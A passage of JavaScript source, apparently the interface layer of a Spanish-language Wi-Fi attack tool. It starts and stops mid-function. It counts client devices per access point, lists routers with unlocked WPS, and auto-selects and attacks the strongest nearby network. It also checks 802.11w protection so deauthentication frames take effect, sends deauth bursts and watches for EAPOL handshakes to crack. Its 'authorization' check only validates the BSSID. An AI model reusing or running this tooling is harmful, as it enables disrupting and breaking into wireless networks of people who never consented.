          if (Array.isArray(lastNets)) {
            lastNets.push({ bssid: k, channel: a.channel, ssid: a.essid || '', signal: 0, security: '' });
          }
        });
        const byB = new Map();
        let ignoredClients = 0;
          (r.clients || []).forEach(c => {
            const k = String(c.bssid || '').toUpperCase();
            // "(not associated)"/BSS vacío/00:00:00:00:00:00 no son APs: no se
            // pintan como red ni se cuentan en los totales por columna.
            if (!k || k === '00:00:00:00:00:00' || k === '(NOT ASSOCIATED)') { ignoredClients++; return; }
            if (!byB.has(k)) byB.set(k, []);
            const mac = String(c.mac || '').toLowerCase();
            if (mac && !byB.get(k).includes(mac)) byB.get(k).push(mac);
          });
          const known = new Set(nets24.map(n => String(n.bssid || '').toUpperCase()));
          nets24.forEach(n => perNetwork.push({ bssid: String(n.bssid || '').toUpperCase(), clients: byB.get(String(n.bssid || '').toUpperCase()) || [] }));
          const unscanned = [...byB.keys()].filter(k => !known.has(k));
          if (ignoredClients) log(`[clientes] ${ignoredClients} cliente(s) no asociados/ignorados.`, 'warn');
          if (unscanned.length) log(`[clientes] BSSID(s) con clientes no escaneados (no se pintan): ${unscanned.join(', ')}`, 'warn');
          const counted = new Map([...byB].filter(([k]) => known.has(k)));
          seenChannels.add(0);
          const found = [...counted.values()].reduce((a, m) => a + m.length, 0);
          lastMsg = `${r.message || 'OK'} global 2,4 (${found} MACs)`;
          log(`[clientes] ${lastMsg}`, 'info');
        } else {
          const reason = (r && r.message) || 'sin medir';
          nets24.forEach(n => skipped.push({ bssid: String(n.bssid || '').toUpperCase(), reason }));
          lastMsg = reason;
          log(`[clientes] global 2,4: ${reason}`, 'warn');
        }
      } catch (e) {
        nets24.forEach(n => skipped.push({ bssid: String(n.bssid || '').toUpperCase(), reason: String(e) }));
        lastMsg = String(e);
        log(`[clientes] global 2,4 error: ${e}`, 'warn');
      }
    } else {
      lastMsg = 'detenido por el usuario';
    }
    // RT73/Linux es 2,4 GHz: 5 GHz no se mide, no se reporta «sin clientes».
    for (const n of fiveGhz) {
      skipped.push({ bssid: n.bssid, reason: 'Fuente Linux 2,4 GHz: no mide 5 GHz' });
    }
    if (fiveGhz.length) log(`[clientes] ${fiveGhz.length} red(es) 5 GHz no medibles con la fuente Linux (2,4 GHz).`, 'warn');
    if (window._clientsCancel) lastMsg = 'detenido por el usuario';
    // WPS: pasada Linux (wash) para la columna; no reutiliza la captura.
    let wps = [];
    if (!window._clientsCancel) {
      if (status) status.textContent = '⏳ clientes: WPS (wash)…';
      try {
        const wr = await window.__invoke('linux_wps_scan', { seconds: 20 });
        if (wr && wr.success && Array.isArray(wr.wps)) {
          wps = wr.wps;
          log(`[wps] Linux wash: ${wps.length} AP(s) con WPS.`, 'ok');
          // wash sólo devuelve APs con WPS: los demás pasan a «–», no a
          // «sin WPS» (no hay IE que lo demuestre).
          const seen = new Set(wps.map(e => String(e.bssid || '').toUpperCase()));
          scannedKeys.forEach(k => {
            if (seen.has(k)) return;
            delete (window._wpsInfo || {})[k];
            const m = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
            if (m) {
              delete m.wps_known; delete m.wps_version; delete m.wps_locked;
              delete m.wps_config_methods; delete m.wps_password_id;
              delete m.wps_state; delete m.wps_seen;
            }
          });
        } else {
          lastMsg = (wr && wr.message) || 'sin WPS';
          log(`[wps] Linux wash: ${lastMsg}`, 'warn');
        }
      } catch (e) { log('[wps] Linux wash error: ' + e, 'warn'); }
    }
    const r = {
      success: seenChannels.size > 0,
      cancelled: !!window._clientsCancel,
      message: seenChannels.size
        ? `Linux: ${seenChannels.size} canal(es) medido(s)`
        : (window._clientsCancel ? 'detenido' : (lastMsg || 'sin medir')),
      route: 'linux',
      seconds_per_freq: secs,
      per_network: perNetwork,
      skipped,
      wps,
      wps_seen: [],
      pcaps: [],
    };
    window._aicLastCaptureEnd = Date.now();
    const stamp = Date.now();
    const measured = new Set();
    ((r && r.per_network) || []).forEach(p => {
      const k = String(p.bssid).toUpperCase();
      measured.add(k);
      window._clientCounts[k] = {
        clients: p.clients || [], seconds: secs, route: (r && r.route) || '', measuredAt: stamp,
      };
    });
    // E0-36: motivo real de las redes que el backend NO pudo medir.
    ((r && r.skipped) || []).forEach(s => {
      const k = String(s.bssid).toUpperCase();
      if (measured.has(k)) return;
      window._clientSkips[k] = s.reason || 'sin medir';
    });
    measured.forEach(k => { delete window._clientSkips[k]; });
    // Poda al fusionar: lo escaneado que no se midió ESTA vez (aunque traiga
    // motivo de skip) no conserva el contador anterior: si no, un AP que
    // pasa a skipped seguiría mostrando el número viejo como fresco.
    scannedKeys.forEach(k => {
      if (!measured.has(k)) {
        delete window._clientCounts[k];
        delete window._clientSkips[k]; // F9 cont.88: no conservar motivo obsoleto
      }
    });
    if (measured.size > 0) window._clientsMeasuredAt = Date.now();
    // Detalle por red CON clientes en el log (la columna se pinta igual;
    // esto deja constancia en la consola de qué se ha visto y dónde).
    let listedClients = 0;
    measured.forEach(k => {
      const cc = (window._clientCounts || {})[k];
      const list = (cc && cc.clients) || [];
      if (!list.length) return;
      const net = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
      const label = net && net.ssid ? `${net.ssid} (${k})` : k;
      if (listedClients < 15) {
        log(`[clientes] ${label}: ${list.length} cliente(s) — ${list.join(', ')}`, 'info');
      }
      listedClients++;
    });
    if (listedClients > 15) log(`[clientes] …y ${listedClients - 15} red(es) más con clientes (ver columna).`, 'info');
    // WPS en la MISMA captura pasiva (ruta AIC: IE WPS de los beacons ya
    // capturados; sin segunda sesión WinUSB — cont. 70).
    const wpsList = (r && Array.isArray(r.wps)) ? r.wps : [];
    const wpsSeen = (r && Array.isArray(r.wps_seen)) ? r.wps_seen : [];
    // Poda al fusionar (cont. 111, espejo de clientes cont. 83): si ESTA
    // captura pasiva produjo datos WPS, lo de escaneos anteriores de los
    // BSSID escaneados que hoy no salieron se borra; si no, la columna
    // mostraría un WPS viejo como si fuera de esta medición.
    if (wpsList.length || wpsSeen.length) {
      const freshWps = new Set();
      wpsList.forEach(e => { const k = String(e.bssid || '').toUpperCase(); if (k) freshWps.add(k); });
      wpsSeen.forEach(k0 => { const k = String(k0 || '').toUpperCase(); if (k) freshWps.add(k); });
      window._wpsInfo = window._wpsInfo || Object.create(null);
      scannedKeys.forEach(k => {
        if (freshWps.has(k)) return;
        delete window._wpsInfo[k];
        const m = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
        if (m) {
          delete m.wps_known; delete m.wps_version; delete m.wps_locked;
          delete m.wps_config_methods; delete m.wps_password_id; delete m.wps_state; delete m.wps_seen;
        }
      });
    }
    if (wpsList.length) {
      mergeWpsEntries(wpsList);
      const wok = wpsList.filter(e => e.wps_version && !e.wps_locked).length;
      log('[wps] ' + wpsList.length + ' router(s) con WPS en la misma captura pasiva (' + wok + ' abierta(s)).', 'ok');
      // Detalle por red en el log (como clientes, cont. 80): primero las
      // abiertas; máx. 15 + resumen. La columna WPS pinta el resto.
      const sortedWps = [...wpsList].sort((a, b) => (a.wps_locked === b.wps_locked ? 0 : (a.wps_locked ? 1 : -1)));
      let shownWps = 0;
      sortedWps.forEach(e => {
        if (shownWps >= 15) return;
        const k = String(e.bssid || '').toUpperCase();
        const net = (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === k);
        const label = net && net.ssid ? `${net.ssid} (${k})` : (e.essid ? `${e.essid} (${k})` : k);
        const d = wpsDetail(e);
        const bits = ['WPS ' + (e.wps_version || '?'), d.methods, d.state, e.wps_locked ? 'LOCKED' : 'abierta']
          .filter(Boolean).join(' · ');
        log(`[wps] ${label}: ${bits}`, e.wps_locked ? 'info' : 'ok');
        shownWps++;
      });
      if (wpsList.length > shownWps) log('[wps] …y ' + (wpsList.length - shownWps) + ' red(es) más con WPS (ver columna).', 'info');
    } else if (r && r.route === 'aic') {
      log('[wps] sin IE WPS en la captura pasiva (no medido ≠ sin WPS).', 'info');
    }
    // Negativo medido: APs vistos sin IE WPS → «sin WPS» (no «–»).
    let sinWps = 0;
    wpsSeen.forEach(k0 => {
      const k = String(k0 || '').toUpperCase();
      if (!k) return;
      const cur = (window._wpsInfo || {})[k];
      if (cur && cur.wps_known) return;
      window._wpsInfo[k] = { ...(cur || {}), wps_seen: true };
      const m = lastNets.find(x => String(x.bssid || '').toUpperCase() === k);
      if (m) m.wps_seen = true;
      sinWps++;
    });
    if (sinWps) log('[wps] ' + sinWps + ' AP(s) vistos sin IE WPS en la pasiva (columna «sin WPS»).', 'info');
    // Las redes sin entrada quedan «–» (con el motivo en el tooltip).
    renderRowsKeepSelection(lastNets);
    refreshSabClients();
    log('[clientes] ' + ((r && r.message) || 'sin mensaje'),
      (r && r.success) ? 'ok' : (r && r.cancelled ? 'warn' : 'warn'));
    ((r && r.pcaps) || []).slice(0, 3).forEach(p => log('[clientes] evidencia pcap: ' + p, 'info'));
    if (r && r.cancelled) log('[clientes] resultado PARCIAL: solo los canales ya medidos.', 'warn');
    const conClientes = measured.size ? [...measured].filter(k => ((window._clientCounts || {})[k]?.clients || []).length > 0).length : 0;
    window._clientsLastStatus = r && r.success
      ? `✓ clientes medidos ${new Date().toLocaleTimeString()} (${conClientes} red(es) con clientes)`
      : (r && r.cancelled ? '◔ clientes: parcial (detenido)' : '✗ clientes: sin medir (ver log)');
    return !!(r && r.success);
  } catch (e) {
    // F6 cont.88: una sesión intentada puede haber restaurado vendor; no
    // dejar `_aicLastCaptureEnd` atrás por un rechazo de transporte.
    window._aicLastCaptureEnd = Date.now();
    window._clientsLastStatus = '✗ clientes: error (ver log)';
    log('[clientes] ' + e, 'error');
    return false;
  } finally {
    window._clientsScanBusy = false;
    window._clientsCancel = false;
    window._aicBusy = false;
    window._autoMeasuring = false;
    if (stopBtn) stopBtn.style.display = 'none';
    if (status) status.textContent = window._clientsLastStatus || '';
    if (btn) { btn.disabled = false; btn.innerHTML = '&#x1F465; Contar clientes'; }
  }
};

window.scanClientsNow = function () { return window.scanAllClientCounts(true); };

// Programa la medición automática pasiva tras un escaneo (cont. 74/76/79):
// arranca tras el escaneo (arranque o rescan incluidos); si hay un
// ataque/captura en curso se POSPONE 10 s (no se pierde) hasta que la antena
// quede libre — Atacar nunca espera a una medición que aún no ha empezado.
// En modo automático se mide a clientsScan.secondsPerFreq por canal (config,
// cont. 84: misma sensibilidad que la manual). El estado
// se indica en #clients-scan-status junto al checkbox.
// 1.0.119: el presupuesto (canales × segundos) sale de get_app_config, no de
// números mágicos en el mensaje (la config subió a 20 canales × 6 s).
async function clientsScanBudgetText() {
  try {
    if (!window._appConfig) window._appConfig = await window.__invoke('get_app_config');
    const cs = (window._appConfig && window._appConfig.clientsScan) || {};
    const secs = parseInt(cs.secondsPerFreq, 10) || 4;
    const maxF = parseInt(cs.maxFreqs, 10) || 8;
    const mins = Math.max(1, Math.round((secs * maxF) / 60));
    return `${maxF} canales × ${secs} s ≈ ${mins} min`;
  } catch (e) { return 'según config clientsScan'; }
}
function setClientsStatus(txt) {
  const el = $('clients-scan-status');
  if (el) el.textContent = txt || '';
}
function clearAutoMeasureTimer() {
  if (window._autoMeasureTimer !== null && window._autoMeasureTimer !== undefined) {
    clearTimeout(window._autoMeasureTimer);
    window._autoMeasureTimer = null;
  }
}
window.scheduleAutoMeasure = function (delayMs) {
  // F13 cont.88: limpiar SIEMPRE, incluso si el checkbox ya está desactivado.
  clearAutoMeasureTimer();
  if (!window._autoClientsEnabled()) {
    log('[clientes] recuento automático desactivado (checkbox «medir clientes»): las columnas Clientes/WPS quedan «–» hasta pulsar «Contar clientes» / «WPS».', 'info');
    setClientsStatus('clientes: automático desactivado');
    return;
  }
  // Medición reciente (<90 s) Y sin redes actuales sin contar: no repetir el
  // gasto de radio en cada rescan. Si hay redes nuevas sin contar, sí medir.
  if (delayMs === undefined && window._clientsMeasuredAt && Date.now() - window._clientsMeasuredAt < 90000) {
    const curNets = lastNets || [];
    const uncovered = curNets.filter(n => !(window._clientCounts || {})[String(n.bssid || '').toUpperCase()]).length;
    if (curNets.length > 0 && uncovered === 0) {
      setClientsStatus('✓ clientes: medidos hace poco (se conserva)');
      return;
    }
  }
  const delay = (typeof delayMs === 'number' && delayMs >= 0) ? delayMs : 250;
  if (delay <= 1000) {
    log('[clientes] medición automática de clientes programada tras el escaneo (se pospone sola si estás atacando).', 'info');
  }
  setClientsStatus('⏳ clientes: programado tras el escaneo…');
  window._autoMeasureTimer = setTimeout(async () => {
    window._autoMeasureTimer = null;
    if (!window._autoClientsEnabled()) return;
    if (window._simpleStop || window._autoStop) return; // F2 cont.88: Detener cancela lo pendiente
    if (window._aicBusy || _attackBusy || window._hunterActive) {
      // OJO: _aicHuntActive NO pospone: el cazador en bucle lo mantiene activo
      // también entre intentos (pausas de 5-30 s con la radio libre), y con
      // la condición anterior la medición nunca llegaba a correr (cont. 78).
      // Si el cazador despierta durante la medición, su runAicHandshake ya
      // espera a _aicBusy (P1) hasta que la sesión pasiva termine.
      if (!window._autoMeasureDeferredLogged) {
        window._autoMeasureDeferredLogged = true;
        log('[auto] medición automática pospuesta hasta que la antena esté libre (ataque/captura en curso)…', 'info');
        setClientsStatus('⏳ clientes: pospuesto (ataque en curso)…');
      }
      window.scheduleAutoMeasure(10000);
      return;
    }
    window._autoMeasureDeferredLogged = false;
    log('[clientes] medición automática pasiva en segundo plano (' + await clientsScanBudgetText() + '; Atacar la precancela)…', 'info');
    try { await window.scanAllClientCounts(false); } catch (e) { log('[scan-auto] ' + e, 'warn'); }
  }, delay);
};

// Detiene el recuento al terminar el canal actual (no deja la radio en monitor).
window.stopClientsScan = function () {
  if (!window._clientsScanBusy) return false;
  window._clientsCancel = true;
  try { Promise.resolve(window.__invoke('clients_scan_cancel')).catch(() => { /* se corta igual */ }); } catch (e) { /* se corta igual */ }
  log('[clientes] cancelación pedida: se detiene al terminar el canal actual.', 'warn');
  return true;
};

window.syncTargetList = function () {
  const sel = $('attack-bssid');
  if (!sel) return;
  // Conserva el objetivo activo al refrescar el dropdown: antes un re-scan
  // (o el scan automático) vaciaba la selección y perdías el objetivo a mitad
  // de un ataque. Si el AP dejó de verse se añade una opción honesta.
  const prev = valOrEmpty(sel.value);
  sel.innerHTML = '<option value="">-- Selecciona una red de la lista --</option>';
  lastNets.forEach(n => {
    const opt   = document.createElement('option');
    opt.value   = n.bssid || '';
    opt.textContent = `${n.ssid}  ·  ${n.bssid || 'sin bssid'}  ·  ${n.security}`;
    sel.appendChild(opt);
  });
  if (prev) {
    const still = lastNets.some(n => (n.bssid || '').toUpperCase() === prev.toUpperCase());
    if (still) {
      sel.value = prev;
    } else {
      const prof = window._profile;
      const ssid = (prof && (prof.bssid || '').toUpperCase() === prev.toUpperCase() && prof.ssid)
        ? prof.ssid : prev;
      const opt = document.createElement('option');
      opt.value = prev;
      opt.textContent = `${ssid}  ·  ${prev}  ·  fuera del último scan`;
      sel.appendChild(opt);
      sel.value = prev;
    }
  }
  renderTargetBar();
};

function getSelectedBssid() {
  const bssid = $('attack-bssid')?.value?.trim();
  if (!bssid) { log('Selecciona un objetivo BSSID en el panel Ataque primero.', 'warn'); return null; }
  return bssid;
}

function valOrEmpty(v) { return String(v ?? '').trim(); }

// SSID del objetivo seleccionado (del último scan). Los inputs SSID de las
// tarjetas se rellenan en selectNetwork, pero aquí no dependemos de eso.
function targetSsid() {
  try {
    const bssid = $('attack-bssid')?.value?.trim();
    if (!bssid) return undefined;
    const n = lastNets.find(x => (x.bssid || '').toUpperCase() === bssid.toUpperCase());
    const s = n?.ssid;
    return (s && !/oculta/i.test(s)) ? s : undefined;
  } catch (e) { return undefined; }
}

// Canal del objetivo seleccionado (del último scan). Como la radio Windows no
// salta de canal, los ataques deben lanzarse en el canal donde ya está el AP.
function selectedChannel() {
  try {
    const bssid = $('attack-bssid')?.value?.trim();
    if (!bssid) return undefined;
    const n = (typeof lastNets !== 'undefined' ? lastNets : []).find(
      x => (x.bssid || '').toUpperCase() === bssid.toUpperCase());
    const ch = n ? parseInt(n.channel) : NaN;
    if (ch >= 1 && ch <= 165) {
      log(`Canal objetivo auto: CH${ch} (del scan).`, 'info');
      return ch;
    }
  } catch (e) { /* sin scan: manual */ }
  return undefined;
}
window.selectedChannel = selectedChannel; // usado también por el JS inline de index.html

// Detectar cuántos clientes asociados tiene el objetivo seleccionado.
// Ruta Linux-only: airodump-ng en WSL2 sobre el canal del objetivo (RT73/2,4 GHz).
window.detectTargetClients = async function () {
  const bssid = getSelectedBssid();
  if (!bssid) { log('[scan-clients] Selecciona un objetivo BSSID primero.', 'warn'); return false; }
  if (window._aicBusy) { log('[scan-clients] captura en curso; espera a que termine.', 'warn'); return false; }
  window._aicCancelRequested = false; // acción manual: vuelve a permitir el crack delegado
  const ch = selectedChannel();
  if (!(ch && window.channelToFreqMhz(ch))) {
    const sabMeta = document.getElementById('sab-meta');
    if (sabMeta) sabMeta.textContent = 'Clientes no determinables: sin canal para el motor Linux.';
    log('[scan-clients] sin canal objetivo para Linux.', 'warn');
    return false;
  }
  window._aicBusy = true;
  let r;
  try {
    r = await linuxClientsScanFallback(ch, 15);
  } catch (e) {
    window._aicBusy = false;
    log('[scan-clients] linux_clients_scan: ' + e, 'warn');
    return false;
  } finally {
    window._aicBusy = false;
  }
  if (!r || !r.success) {
    log('[scan-clients] ' + ((r && r.message) || 'sin clientes medibles'), 'warn');
    return false;
  }
  const cs = (r.clients || []).filter(c => String(c.bssid || '').toUpperCase() === bssid.toUpperCase());
  const macs = cs.map(c => c.mac).filter(Boolean);
  const list = cs.map(c => `${c.mac} (${c.frames})`).join(', ');
  window._clientCounts[String(bssid).toUpperCase()] = {
    clients: macs, seconds: 15, route: 'linux', measuredAt: Date.now(),
  };
  try { renderRowsKeepSelection(lastNets); } catch (e) { /* tabla aún sin pintar */ }
  const sabMeta = document.getElementById('sab-meta');
  if (sabMeta) {
    const base = sabMeta.dataset.base || (sabMeta.textContent || '').split(' · 👥')[0];
    sabMeta.dataset.base = base;
    sabMeta.textContent = base + ` · 👥 ${macs.length} cliente(s)` + (list ? ` · ${list}` : '');
  }
  log(`[scan-clients] ${macs.length} cliente(s) para ${bssid} (Linux)`, macs.length > 0 ? 'ok' : 'warn');
  return macs.length > 0;
};

function autoSelectStrongest() {
  if (!lastNets.length) {
    log('Primero escanea redes para seleccionar automáticamente el objetivo más fuerte.', 'warn');
    return null;
  }
  const strongest = lastNets.reduce((a, b) => (a.signal ?? -1) > (b.signal ?? -1) ? a : b);
  const sel = document.getElementById('attack-bssid');
  if (sel) {
    sel.value = strongest.bssid || '';
    log(`Objetivo auto-seleccionado: ${strongest.ssid || 'Red oculta'} (${strongest.bssid}) · ${strongest.signal}% · CH${strongest.channel || '?'} · ${strongest.security}`, 'ok');
    window.syncTargetEverywhere(strongest.bssid, strongest.ssid, strongest.channel);
    renderTargetBar();
  }
  return strongest.bssid || null;
}

window.scanAndAutoAttack = async function () {
  const btn = document.getElementById('scanBtn');
  if (btn) { btn.disabled = true; btn.textContent = 'Escaneando…'; }
  log('Escaneo automático previo al auto-ataque…', 'warn');
  try {
    const result = await window.__invoke('scan_wifi');
    const nets = result?.networks || [];
    lastNets = [...nets];
    syncTargetList();
    renderHeader(`${nets.length} redes encontradas`);
    renderRows(nets);
    if (!nets.length) {
      // Sin límites: fallback al scan USB crudo antes de rendirse.
      log('netsh sin redes — probando escaneo USB crudo para el auto-ataque…', 'info');
      await window.usbRawScan();
      if (!lastNets.length) {
        log('No se encontraron redes (netsh ni USB crudo). No se puede iniciar auto-ataque.', 'warn');
        return;
      }
    }
    const bssid = autoSelectStrongest();
    if (!bssid) return;
    await window.startAutoAttack();
  } catch (err) {
    log('Scan & Auto-Attack error: ' + err, 'error');
  } finally {
    const btn = document.getElementById('scanBtn');
    if (btn) { btn.disabled = false; btn.innerHTML = '&#x1F50D; Escanear ahora'; }
  }
};

// ── Lock de UI durante un ataque ──────────────────────────────────────────
// Mientras hay un ataque en curso (bg o síncrono) todos los botones .atk-btn
// del tab Ataque se deshabilitan salvo el de parada; así no hay duda de si
// «está atacando» y no se pueden lanzar dos procesos RF a la vez.
let _attackBusy = false;
let _attackWatchdog = null;
const ATTACK_BTN_SEL = '#tab-attack .atk-btn';
const ATTACK_WATCHDOG_MS = 10 * 60 * 1000;

// El watchdog NO debe dispararse mientras la UI espera la confirmación del
// usuario (medido 2026-11-22: un modal abierto 35 min liberó el lock a los 10).
function armAttackWatchdog() {
  if (_attackWatchdog) clearTimeout(_attackWatchdog);
  _attackWatchdog = setTimeout(() => {
    // 1.0.115: con una captura AIC en curso el backend está ocupado de
    // forma legítima (las 3 variantes de simpleAttack superan los 10 min
    // de sobra: medido 2026-12-12, el watchdog liberó la UI a mitad del
    // intento 3 y se montó un segundo ataque encima). Rearmar y esperar.
    if (window._aicBusy) {
      log('Watchdog: la captura AIC sigue en curso; no se libera el lock (backend ocupado).', 'info');
      armAttackWatchdog();
      return;
    }
    log('Watchdog: ataque sin respuesta 10 min — liberando lock de UI.', 'warn');
    currentAttackId = null;
    // 1.0.107 último recurso: sin esto, si la orquestación quedó esperando
    // un evento que nunca llega, el single-flight bloquea todo Atacar
    // hasta reiniciar la app.
    window._simpleOrchestrating = false;
    setAttackRunning(false);
  }, ATTACK_WATCHDOG_MS);
}

// Indicador de "trabajando": cronómetro + barra animada hasta que llegue un
// porcentaje real ( Muchas etapas de hashcat no emiten % ).
let _attackElapsedTimer = null;
let _attackStartTs = 0;
let _attackHasRealProgress = false;
let _attackBaseLabel = '';
function fmtElapsed(ms) {
  const s = Math.max(0, Math.floor(ms / 1000));
  return String(Math.floor(s / 60)).padStart(2, '0') + ':' + String(s % 60).padStart(2, '0');
}
function setAttackRunning(on, label) {
  _attackBusy = !!on;
  if (_attackElapsedTimer) { clearInterval(_attackElapsedTimer); _attackElapsedTimer = null; }
  if (on) {
    _attackStartTs = Date.now();
    _attackBaseLabel = label || 'Ataque en curso…';
    _attackHasRealProgress = false;
    _attackElapsedTimer = setInterval(() => {
      const lbl = $('attack-status-label');
      if (lbl) lbl.textContent = _attackBaseLabel + ' · ⏱ ' + fmtElapsed(Date.now() - _attackStartTs);
      if (!_attackHasRealProgress) {
        const bar = $('progress-bar');
        if (bar) {
          const pct = 8 + (Math.floor(Date.now() / 700) % 10) * 1.2;
          bar.style.width = pct.toFixed(0) + '%';
          bar.textContent = 'TRABAJANDO… ' + fmtElapsed(Date.now() - _attackStartTs);
        }
      }
    }, 1000);
  }
  if (_attackWatchdog) { clearTimeout(_attackWatchdog); _attackWatchdog = null; }
  const tab = document.getElementById('tab-attack');
  if (tab) tab.classList.toggle('attack-running', _attackBusy);
  document.querySelectorAll(ATTACK_BTN_SEL).forEach(b => {
    b.disabled = _attackBusy || (b.id === 'simple-attack-btn' && !!window._pmfBlocked);
  });
  document.querySelectorAll('#tab-attack .atk-stop').forEach(b => { b.disabled = false; });
  const status = document.getElementById('attack-status-bar');
  if (status) {
    status.style.display = _attackBusy ? 'flex' : 'none';
    if (_attackBusy) {
      const lbl = document.getElementById('attack-status-label');
      if (lbl) lbl.textContent = label || 'Ataque en curso…';
    }
  }
  const scanBtn = document.getElementById('scanBtn');
  if (scanBtn) scanBtn.disabled = _attackBusy;
  if (_attackBusy) armAttackWatchdog();
}
function attackIsBusy() { return _attackBusy; }

// ── E0-20 fase 1: gate MFPC/MFPR (fail-closed) ─────────────────────────────
// Un deauth sin protección contra un AP con PMF obligatorio se ignora. Antes
// de atacar se capturan beacons del BSSID y se parsea el RSN IE. Si MFPR=1 o
// no se puede confirmar, el botón Atacar QUEDA BLOQUEADO con motivo visible.
window._pmfInfo = null;
window._pmfBlocked = false;
let _pmfCheckedFor = '';

function applyPmfGate(note) {
  const el = $('pmf-gate-note');
  const btn = $('simple-attack-btn');
  if (el) {
    el.textContent = note;
    el.style.color = window._pmfBlocked ? 'var(--orange, #e6b455)' : 'var(--muted)';
  }
  if (btn && !_attackBusy) {
    btn.disabled = !!window._pmfBlocked;
    btn.title = window._pmfBlocked ? (note || 'PMF: usa Linux (WSL2)') : '';
  }
}

window.checkPmfGate = async function (bssid, channel) {
  if (!bssid) { window._pmfBlocked = false; applyPmfGate(''); return true; }
  const key = String(bssid).toUpperCase();
  if (_pmfCheckedFor === key && window._pmfInfo) return !window._pmfBlocked;
  _pmfCheckedFor = key;
  window._pmfInfo = { mfpr: null, mfpc: null, beacons: 0, error: 'Comprobando PMF…' };
  window._pmfBlocked = true;
  applyPmfGate('Comprobando PMF (802.11w)…');
  try {
    const rep = await window.__invoke('detect_adapters');
    const roles0 = window.uifipillPickRoles((rep && rep.adapters) || []);
    const ad = roles0.monitor;
    if (!ad && window.uifipillIsAic(roles0.any)) {
      // 1.0.111: única radio = AIC8800D80. Por Npcap nunca medirá PMF
      // (monitor sin RX medido): no repetir el WARN en cada ataque. El
      // MFPR real lo lee el worker del beacon RSN durante la captura.
      // Se conserva la caché (_pmfCheckedFor) para avisar una sola vez.
      window._pmfInfo = { mfpr: null, mfpc: null, beacons: 0, error: 'sin monitor Npcap (radio AIC)' };
      window._pmfBlocked = false;
      applyPmfGate('⚠ PMF sin medir por Npcap (radio AIC): deauth permitido; el worker verificará MFPR desde el beacon RSN.');
      log('[PMF] ' + key + ': sin monitor Npcap (radio AIC8800D80); PMF se verificará desde el beacon RSN en la captura. No se repite por objetivo.', 'info');
      return true;
    }
    if (!ad) throw new Error('sin adaptador monitor/Npcap');
    // El gate solo es fiable si la radio está en monitor y EN EL CANAL del objetivo.
    const ch = parseInt(channel) || selectedChannel() || 0;
    try {
      const st = await window.__invoke('monitor_status', { ifaceGuid: ad.guid });
      if (!st || !/monitor/i.test(st.mode || '')) {
        const am = await window.__invoke('activate_monitor', { ifaceGuid: ad.guid, channel: ch || null });
        if (!(am && am.success)) throw new Error((am && am.message) || 'no se pudo activar monitor');
      }
    } catch (e) { throw new Error('monitor: ' + e); }
    if (ch >= 1 && ch <= 14) {
      const cr = await window.__invoke('set_monitor_channel', { ifaceGuid: ad.guid, channel: ch });
      if (!(cr && cr.success && parseInt(cr.channel) === ch)) {
        throw new Error('monitor no movido al CH' + ch + ': ' + ((cr && cr.message) || 'sin confirmación'));
      }
    }
    // M-15: captura universal. Un hotspot/móvil o un canal congestionado
    // puede no emitir beacons en 6 s. Se reintenta con 12 s antes de decidir.
    let info = null;
    for (const secs of [6, 12]) {
      const cap = await window.__invoke('native_capture', { ifaceGuid: ad.guid, durationSecs: secs });
      if (!(cap && cap.success && cap.output_file)) continue;
      const p = await window.__invoke('parse_pmf', { pcapPath: cap.output_file, bssid: key });
      if (p && (p.mfpr === true || p.mfpr === false)) { info = p; break; }
      info = p;
    }
    if (!info) throw new Error('sin captura PMF');
    window._pmfInfo = info;
    if (info.mfpr === true) {
      window._pmfBlocked = true;
      applyPmfGate('⛔ PMF obligatorio (MFPR=1): el deauth sin protección no entra. Objetivo no atacable con la vía Windows actual.');
      log('[PMF] MFPR=1 detectado en ' + key + ': deauth bloqueado (802.11w). Requiere vía PMF-aware (en investigación).', 'error');
    } else if (info.mfpr === false) {
      window._pmfBlocked = false;
      applyPmfGate(info.mfpc ? '✓ PMF opcional (MFPC=1): deauth permitido.' : '✓ Sin PMF: deauth permitido.');
      log('[PMF] ' + key + ': MFPC=' + (info.mfpc ? '1' : '0') + ' MFPR=0 · ' + info.beacons + ' beacon(s). Deauth permitido.', 'ok');
    } else {
      // M-15 (decisión del usuario): si no se ven beacons no se asume PMF
      // obligatorio. Solo se bloquea MFPR=1 CONFIRMADO. El cazador comprueba
      // RX/canal antes de transmitir, así que "desconocido" no autoriza a
      // transmitir a ciegas.
      window._pmfBlocked = false;
      applyPmfGate('⚠ PMF desconocido: deauth permitido; el cazador verificará RX/canal antes de TX.');
      log('[PMF] ' + key + ': RSN no confirmado (' + (info.error || 'sin beacons') +
          '). No se bloquea (solo MFPR=1 confirmado bloquea); el cazador verificará RX/canal antes de TX.', 'warn');
    }
  } catch (e) {
    // Un error de medición NO deja la app sin cazar (M-15), pero tampoco se
    // cachea como veredicto: si fue un fallo transitorio, se vuelve a medir.
    _pmfCheckedFor = null;
    window._pmfBlocked = false;
    applyPmfGate('⚠ PMF no medido: deauth permitido; el cazador verificará RX/canal antes de TX.');
    log('[PMF] No se pudo medir PMF de ' + key + ': ' + e +
        '. No se bloquea (solo MFPR=1 confirmado); el cazador verificará RX/canal antes de TX.', 'warn');
  }
  return !window._pmfBlocked;
};

// ── E0-20 fase 2: ráfaga deauth + watcher EAPOL ────────────────────────────
window._eapolSeen = false;
listen('eapol-detected', (ev) => {
  try {
    const d = ev.payload || {};
    window._eapolSeen = true;
    log('[EAPOL] ⚡Detectado de ' + (d.bssid || '?') + ' (' + (d.packets || 0) + ' paquetes). Deteniendo deauth para no romper M3/M4.', 'ok');
  } catch {}
}).catch(() => {});

window.deauthBurst = async function (args) {
  const bssid = String(args.bssid || '').toUpperCase();
  const ch = parseInt(args.channel) || selectedChannel() || 0;
  const da = args.target_mac || null;
  if (!bssid || !ch) throw new Error('deauth_burst sin BSSID/canal válido');
  if (!(await window.ensureAttackTargetAuthorized({
    bssid, ssid: args.ssid || '', channel: ch, source: 'deauthBurst',
  }))) return { success: false, message: 'bloqueado: objetivo sin BSSID válido', passes: 0 };
  // Un único stream de TX: nunca solapar ráfagas del cazador y del ataque IA.
  if (window._deauthRunning) {
    log('[deauth] ya hay una ráfaga en curso; esta se omite.', 'warn');
    return { success: false, message: 'TX ocupado por otra ráfaga', passes: 0 };
  }
  window._deauthRunning = true;
  try {
  const rep = await window.__invoke('detect_adapters');
  const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
  const ad = roles.monitor;
  if (!ad) throw new Error('sin adaptador monitor para la captura');
  if (roles.txManaged && ad.guid === roles.txManaged.guid) {
